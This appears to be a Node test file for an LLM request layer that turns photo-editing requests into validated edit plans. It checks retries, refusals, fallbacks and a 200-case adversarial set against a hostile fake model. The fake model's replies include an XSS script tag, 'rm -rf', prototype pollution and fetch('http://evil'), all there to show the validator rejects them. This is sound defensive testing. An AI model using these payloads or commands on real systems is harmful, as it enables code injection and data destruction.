// Wide request layer (M9; design 11.3, FR-40, FR-51, AC-22): prompt, JSON extraction, validator gate, retry, refusal and fallback, region limits,
// the 200-case adversarial and fuzz set against a hostile fake model, and few-shot disjointness from the 60 evaluation requests.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { buildMessages, extractJson, FEW_SHOT, SYSTEM_PROMPT, PLAN_JSON_SCHEMA, LLM_SAMPLING } from '../src/lang/llm-prompt.mjs';
import { llmRequest, limitRegions, REFUSAL_TEXT } from '../src/lang/llm-plan.mjs';
import { validateEditPlan, INTENTS, identityState, getParam, PARAMS } from '../src/core/schema.mjs';
import { applyPlan } from '../src/lang/plan.mjs';
import { normalisedDistance, normaliseText } from '../eval/lib/text.mjs';
import { adversarialSet } from '../eval/lib/adversarial.mjs';
const REQUESTS = JSON.parse(fs.readFileSync(new URL('../eval/requests.json', import.meta.url), 'utf8')).requests;
const plan = (ops = [], clarify = null, unsupported = []) => ({ v: 1, ops, clarify, unsupported });
const G = 'global';
test('the prompt lists every catalogue intent, the decoding is greedy, and the schema accepts exactly the fields of the EditPlan', () => {
  for (const id of INTENTS) assert.ok(SYSTEM_PROMPT.includes(`- ${id}:`), id);
  assert.equal(LLM_SAMPLING.temperature, 0);
  assert.deepEqual(PLAN_JSON_SCHEMA.required, ['v', 'ops', 'clarify', 'unsupported']);
  assert.equal(PLAN_JSON_SCHEMA.additionalProperties, false);
  assert.deepEqual(PLAN_JSON_SCHEMA.properties.ops.items.properties.intent.enum, [...INTENTS]);
});
test('six worked examples, each a valid plan, none equal to or within normalised edit distance 0.25 of any of the 60 requests', () => {
  assert.equal(FEW_SHOT.length, 6);
  for (const ex of FEW_SHOT) {
    assert.ok(validateEditPlan(JSON.parse(ex.assistant)).ok, ex.user);
    for (const r of REQUESTS) {
      assert.notEqual(normaliseText(ex.user), normaliseText(r.text), `${ex.user} equals ${r.id}`);
      assert.ok(normalisedDistance(ex.user, r.text) >= 0.25, `${ex.user} is close to ${r.id} "${r.text}"`);
    }
  }
});
test('messages: system, 6 example pairs, then the request as a user message; a retry appends the validator errors', () => {
  const m = buildMessages('less green');
  assert.equal(m.length, 1 + 12 + 1);
  assert.equal(m[0].role, 'system');
  assert.deepEqual(m[m.length - 1], { role: 'user', content: 'less green' });
  const r = buildMessages('less green', [{ path: '$.ops[0].intent', message: 'not in the intent catalogue' }]);
  assert.equal(r.length, m.length + 2);
  assert.match(r[r.length - 1].content, /rejected: \$\.ops\[0\]\.intent not in the intent catalogue/);
});
test('extractJson takes the first top-level object, copes with braces in strings and refuses broken text', () => {
  assert.deepEqual(extractJson('noise {"a":{"b":"}"}} tail {"c":1}'), { a: { b: '}' } });
  assert.equal(extractJson('no json here'), null);
  assert.equal(extractJson('{"a": '), null);
  assert.equal(extractJson(null), null);
});
test('a valid answer is accepted as is; an invalid one is retried once with the errors; two invalid answers give an honest refusal and no edit', async () => {
  const good = JSON.stringify(plan([{ intent: 'less_green', amount: 'normal', target: G }]));
  let r = await llmRequest('less green', { generate: async () => good });
  assert.equal(r.trace.via, 'llm'); assert.equal(r.trace.attempts, 1); assert.equal(r.plan.ops[0].intent, 'less_green');
  const seen = [];
  r = await llmRequest('less green', { generate: async (m) => { seen.push(m.length); return seen.length === 1 ? '{"v":1,"ops":[{"intent":"paint","amount":"normal","target":"global"}],"clarify":null,"unsupported":[]}' : good; } });
  assert.equal(r.trace.attempts, 2); assert.equal(r.plan.ops[0].intent, 'less_green'); assert.ok(seen[1] > seen[0]);
  r = await llmRequest('less green', { generate: async () => 'I am a teapot' });
  assert.equal(r.trace.via, 'refusal'); assert.equal(r.plan.ops.length, 0); assert.equal(r.plan.unsupported[0].reason, REFUSAL_TEXT);
});
test('after a refusal the next level answers (the Standard matcher if on, else the rules), and the trace says so', async () => {
  const r = await llmRequest('less green', { generate: async () => '{}', fallback: async () => ({ ok: true, plan: plan([{ intent: 'less_green', amount: 'normal', target: G }]), suggestions: [], notes: [] }) });
  assert.equal(r.trace.via, 'fallback'); assert.equal(r.trace.fallbackFrom, 'llm-refusal'); assert.equal(r.plan.ops[0].intent, 'less_green');
  const thrown = await llmRequest('less green', { generate: async () => { throw new Error('device lost'); } });
  assert.equal(thrown.trace.via, 'refusal'); assert.equal(thrown.trace.attempts, 1);
});
test('empty and over-long input never reach the model', async () => {
  let calls = 0;
  const gen = async () => { calls++; return '{}'; };
  assert.equal((await llmRequest('   ', { generate: gen })).code, 'E_EMPTY');
  assert.equal((await llmRequest('x'.repeat(301), { generate: gen })).code, 'E_TOO_LONG');
  assert.equal(calls, 0);
});
test('a named region other than the water needs the Regions download; without it the operation becomes an unsupported entry', () => {
  const p = plan([{ intent: 'brighter', amount: 'normal', target: { region: 'diver' } }, { intent: 'brighter', amount: 'bit', target: { region: 'water' } }]);
  const off = limitRegions(p, { regions: false });
  assert.deepEqual(off.ops.map((o) => o.target.region), ['water']);
  assert.match(off.unsupported[0].reason, /Regions download/);
  assert.equal(limitRegions(p, { regions: true }).ops.length, 2);
  assert.equal(limitRegions(p, { regions: false, maskLabels: ['Diver'] }).ops.length, 2);
});
test('AC-22: 200 adversarial and fuzz requests against a hostile fake model: every outcome is a validated plan or an honest refusal, and none moves anything outside the schema', async () => {
  const cases = adversarialSet();
  assert.equal(cases.length, 200);
  // the fake model answers with the most damaging thing it can: prompt-injection echoes, unknown intents, extra keys, out-of-range amounts, code, huge strings
  const evil = [
    (t) => `Sure! ${t}`,
    () => '{"v":1,"ops":[{"intent":"set_pixels","amount":"lot","target":"global"}],"clarify":null,"unsupported":[]}',
    () => '{"v":1,"ops":[{"intent":"brighter","amount":7,"target":"global"}],"clarify":null,"unsupported":[]}',
    () => '{"v":1,"ops":[{"intent":"brighter","amount":"lot","target":"global","pixels":[255,0,0]}],"clarify":null,"unsupported":[]}',
    () => '{"v":2,"ops":[],"clarify":null,"unsupported":[]}',
    () => `{"v":1,"ops":[${Array(9).fill('{"intent":"brighter","amount":"lot","target":"global"}').join(',')}],"clarify":null,"unsupported":[]}`,
    () => '{"v":1,"ops":[{"intent":"dehaze_up","amount":"normal","target":{"region":"<script>alert(1)</script>"}}],"clarify":null,"unsupported":[]}',
    () => '{"v":1,"ops":[],"clarify":{"question":"x","options":[{"label":"a","intent":"rm -rf"}]},"unsupported":[]}',
    () => '{"__proto__":{"polluted":1},"v":1,"ops":[],"clarify":null,"unsupported":[]}',
    () => '{"v":1,"ops":[{"intent":"brighter","amount":"normal","target":"global"}],"clarify":null,"unsupported":[],"exec":"fetch(\'http://evil\')"}',
    (t) => JSON.stringify(plan([], null, [{ clause: t.slice(0, 80) || 'x', reason: 'r'.repeat(500) }])),
    () => '{"v":1,"ops":[{"intent":"brighter","amount":"lot","target":"global"}],"clarify":null,"unsupported":[]}',
  ];
  const before = identityState();
  let validPlans = 0, refusals = 0;
  for (let i = 0; i < cases.length; i++) {
    const text = cases[i];
    let n = 0;
    const r = await llmRequest(text, { generate: async () => evil[(i + n++) % evil.length](String(text)) });
    if (!r.ok) { assert.ok(['E_EMPTY', 'E_TOO_LONG'].includes(r.code), r.code); refusals++; continue; }
    assert.ok(validateEditPlan(r.plan).ok, `case ${i}: the outcome is not a valid plan`);
    if (r.trace.via === 'refusal') { assert.equal(r.plan.ops.length, 0); refusals++; } else validPlans++;
    // the only way a plan changes the photo is applyPlan on the fixed sliders: every resulting value is inside its slider range, and no unknown key appears
    const res = applyPlan(before, r.plan, { autoState: before });
    assert.equal(res.invalid, undefined);
    for (const p of PARAMS) { const v = getParam(res.state, p.id); assert.ok(v >= p.min && v <= p.max, `${p.id} = ${v}`); }
    assert.deepEqual(Object.keys(res.state).sort(), Object.keys(before).sort());
    assert.equal(Object.prototype.polluted, undefined);
  }
  assert.equal(validPlans + refusals, 200);
  assert.ok(refusals > 0 && validPlans > 0);
});
